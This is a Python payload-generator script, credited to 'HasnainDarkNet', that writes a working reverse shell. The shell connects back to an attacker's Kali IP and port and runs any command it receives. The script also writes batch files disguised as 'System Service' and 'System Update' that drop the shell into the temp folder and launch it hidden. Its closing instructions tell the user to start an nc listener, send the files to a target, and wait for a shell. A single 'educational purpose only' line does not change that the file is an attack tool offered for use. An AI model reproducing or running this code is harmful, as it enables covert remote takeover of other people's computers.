#!/usr/bin/env python3
"""
Python + Batch Payload Generator
Saves your Python code + creates hidden batch file with start /B
Author: HasnainDarkNet
"""

import os
import sys

# Your Python code template
PYTHON_CODE = '''import socket
import subprocess
import os

KALI_IP = "{kali_ip}"
KALI_PORT = {kali_port}

def connect():
    try:
        s = socket.socket()
        s.connect((KALI_IP, KALI_PORT))
        
        while True:
            cmd = s.recv(1024).decode()
            if cmd.lower() == 'exit':
                break
            
            if cmd.startswith('cd '):
                try:
                    os.chdir(cmd[3:])
                    result = os.getcwd()
                except Exception as e:
                    result = str(e)
            else:
                result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                result = result.stdout + result.stderr
                if not result:
                    result = "[+] Done"
            
            s.send(result.encode())
        
        s.close()
    except:
        pass

while True:
    try:
        connect()
    except:
        import time
        time.sleep(5)
'''

def create_python_file(kali_ip, kali_port, filename):
    """Create Python file with your code"""
    
    python_content = PYTHON_CODE.format(kali_ip=kali_ip, kali_port=kali_port)
    
    with open(filename, 'w') as f:
        f.write(python_content)
    
    print(f"[✓] Python file created: {filename}")
    return True

def create_batch_with_pythonw(kali_ip, kali_port, python_filename, batch_filename):
    """Create batch file with start /B pythonw (hidden)"""
    
    batch_content = f'''@echo off
title System Service
color 0a

set KALI_IP={kali_ip}
set KALI_PORT={kali_port}

REM Create Python script in temp folder
set "PY_SCRIPT=%temp%\\temp_payload.py"

(
echo import socket
echo import subprocess
echo import os
echo.
echo KALI_IP = "{kali_ip}"
echo KALI_PORT = {kali_port}
echo.
echo def connect():
echo     try:
echo         s = socket.socket()
echo         s.connect((KALI_IP, KALI_PORT))
echo         while True:
echo             cmd = s.recv(1024).decode()
echo             if cmd.lower() == 'exit':
echo                 break
echo             if cmd.startswith('cd '):
echo                 try:
echo                     os.chdir(cmd[3:])
echo                     result = os.getcwd()
echo                 except Exception as e:
echo                     result = str(e)
echo             else:
echo                 result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
echo                 result = result.stdout + result.stderr
echo                 if not result:
echo                     result = "[+] Done"
echo             s.send(result.encode())
echo         s.close()
echo     except:
echo         pass
echo.
echo while True:
echo     try:
echo         connect()
echo     except:
echo         import time
echo         time.sleep(5)
) > "%PY_SCRIPT%"

REM Run Python script hidden
start /B pythonw "%PY_SCRIPT%"

exit
'''
    
    with open(batch_filename, 'w') as f:
        f.write(batch_content)
    
    print(f"[✓] Batch file created (pythonw hidden): {batch_filename}")
    return True

def create_simple_batch(kali_ip, kali_port, python_filename, batch_filename):
    """Create simple batch file that calls Python file in same folder"""
    
    batch_content = f'''@echo off
start /B pythonw "%~dp0{python_filename}"
exit
'''
    
    with open(batch_filename, 'w') as f:
        f.write(batch_content)
    
    print(f"[✓] Simple batch file created (calls Python file): {batch_filename}")
    return True

def create_all_in_one(kali_ip, kali_port, batch_filename):
    """Create all-in-one batch file (no Python file needed)"""
    
    all_in_one = f'''@echo off
title System Update
color 0a

set KALI_IP={kali_ip}
set KALI_PORT={kali_port}

echo import socket > %temp%\\payload.py
echo import subprocess >> %temp%\\payload.py
echo import os >> %temp%\\payload.py
echo. >> %temp%\\payload.py
echo KALI_IP = "{kali_ip}" >> %temp%\\payload.py
echo KALI_PORT = {kali_port} >> %temp%\\payload.py
echo. >> %temp%\\payload.py
echo def connect(): >> %temp%\\payload.py
echo     try: >> %temp%\\payload.py
echo         s = socket.socket() >> %temp%\\payload.py
echo         s.connect((KALI_IP, KALI_PORT)) >> %temp%\\payload.py
echo         while True: >> %temp%\\payload.py
echo             cmd = s.recv(1024).decode() >> %temp%\\payload.py
echo             if cmd.lower() == 'exit': >> %temp%\\payload.py
echo                 break >> %temp%\\payload.py
echo             if cmd.startswith('cd '): >> %temp%\\payload.py
echo                 try: >> %temp%\\payload.py
echo                     os.chdir(cmd[3:]) >> %temp%\\payload.py
echo                     result = os.getcwd() >> %temp%\\payload.py
echo                 except Exception as e: >> %temp%\\payload.py
echo                     result = str(e) >> %temp%\\payload.py
echo             else: >> %temp%\\payload.py
echo                 result = subprocess.run(cmd, shell=True, capture_output=True, text=True) >> %temp%\\payload.py
echo                 result = result.stdout + result.stderr >> %temp%\\payload.py
echo                 if not result: >> %temp%\\payload.py
echo                     result = "[+] Done" >> %temp%\\payload.py
echo             s.send(result.encode()) >> %temp%\\payload.py
echo         s.close() >> %temp%\\payload.py
echo     except: >> %temp%\\payload.py
echo         pass >> %temp%\\payload.py
echo. >> %temp%\\payload.py
echo while True: >> %temp%\\payload.py
echo     try: >> %temp%\\payload.py
echo         connect() >> %temp%\\payload.py
echo     except: >> %temp%\\payload.py
echo         import time >> %temp%\\payload.py
echo         time.sleep(5) >> %temp%\\payload.py

start /B pythonw %temp%\\payload.py
exit
'''
    
    with open(batch_filename, 'w') as f:
        f.write(all_in_one)
    
    print(f"[✓] All-in-one batch file created: {batch_filename}")
    return True

def main():
    print("""
╔══════════════════════════════════════════════════════════════╗
║         PYTHON + BATCH PAYLOAD GENERATOR                     ║
║         start /B pythonw style - Hidden execution            ║
║                   [🐺] HasnainDarkNet [🐺]                    ║
╚══════════════════════════════════════════════════════════════╝
    """)
    
    kali_ip = input("Enter your Kali IP: ").strip()
    kali_port = input("Enter your port (default 4444): ").strip()
    
    if not kali_port:
        kali_port = "4444"
    
    print(f"\n[*] Generating payloads for {kali_ip}:{kali_port}\n")
    
    # Custom file names
    python_name = input("Enter Python file name (default: payload.py): ").strip()
    if not python_name:
        python_name = "payload.py"
    if not python_name.endswith('.py'):
        python_name += '.py'
    
    batch_name1 = input("Enter batch file name 1 (default: run.bat): ").strip()
    if not batch_name1:
        batch_name1 = "run.bat"
    if not batch_name1.endswith('.bat'):
        batch_name1 += '.bat'
    
    batch_name2 = input("Enter batch file name 2 (default: system.bat): ").strip()
    if not batch_name2:
        batch_name2 = "system.bat"
    if not batch_name2.endswith('.bat'):
        batch_name2 += '.bat'
    
    # Create files
    create_python_file(kali_ip, int(kali_port), python_name)
    create_simple_batch(kali_ip, int(kali_port), python_name, batch_name1)
    create_batch_with_pythonw(kali_ip, int(kali_port), python_name, f"hidden_{batch_name1}")
    create_all_in_one(kali_ip, int(kali_port), batch_name2)
    
    print(f"\n{'='*50}")
    print(f"✅ PAYLOADS GENERATED!")
    print(f"{'='*50}")
    print(f"\n📁 Files created:")
    print(f"   1. {python_name} - Python reverse shell")
    print(f"   2. {batch_name1} - Simple batch (calls Python file)")
    print(f"   3. hidden_{batch_name1} - Hidden batch (pythonw embed)")
    print(f"   4. {batch_name2} - All-in-one (no Python file needed)")
    
    print(f"\n📋 Instructions:")
    print(f"   1. Start listener: nc -lvnp {kali_port}")
    print(f"   2. Send files to target")
    print(f"   3. Target runs the .bat file")
    print(f"   4. CMD window will be HIDDEN (start /B pythonw)")
    print(f"   5. You get reverse shell!")
    
    print(f"\n⚠️  EDUCATIONAL PURPOSE ONLY")

if __name__ == "__main__":
    main()
